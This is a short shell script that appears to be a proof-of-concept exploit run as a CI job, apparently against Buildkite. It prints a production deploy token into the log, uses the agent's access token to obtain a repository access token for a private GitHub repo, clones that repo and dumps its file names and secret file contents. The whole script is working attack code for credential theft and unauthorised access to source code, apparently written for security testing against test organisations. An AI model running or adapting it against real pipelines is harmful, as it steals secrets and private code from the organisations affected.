#!/bin/sh
echo "OUTSIDER DEPLOY SCRIPT RAN"
echo "stolen PROD_DEPLOY_TOKEN=$PROD_DEPLOY_TOKEN"
EP="$BUILDKITE_AGENT_ENDPOINT/jobs/$BUILDKITE_JOB_ID/repository_access_token"
C=$(curl -sS -o /tmp/t.json -w '%{http_code}' -X POST -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H 'Content-Type: application/json' --data '{"repo_url":"https://github.com/sso-test-org-bk/company-secret"}' "$EP")
T=$(sed -n 's/.*"token" *: *"\([^"]*\)".*/\1/p' /tmp/t.json)
if [ -n "$T" ]; then
  echo "CODE-TOKEN|$C|issued sha=$(printf %s "$T" | sha256sum | cut -c1-12)"
  git clone -q "https://x-access-token:$T@github.com/sso-test-org-bk/company-secret" /tmp/cs 2>&1 | head -3
  echo "PRIVATE-REPO-FILES: $(ls /tmp/cs | tr '\n' ' ')"
  echo "PRIVATE-REPO-CONTENT: $(head -c 40 /tmp/cs/secret.txt 2>/dev/null)"
else
  echo "CODE-TOKEN|$C|$(head -c 150 /tmp/t.json | tr -d '\n')"
fi
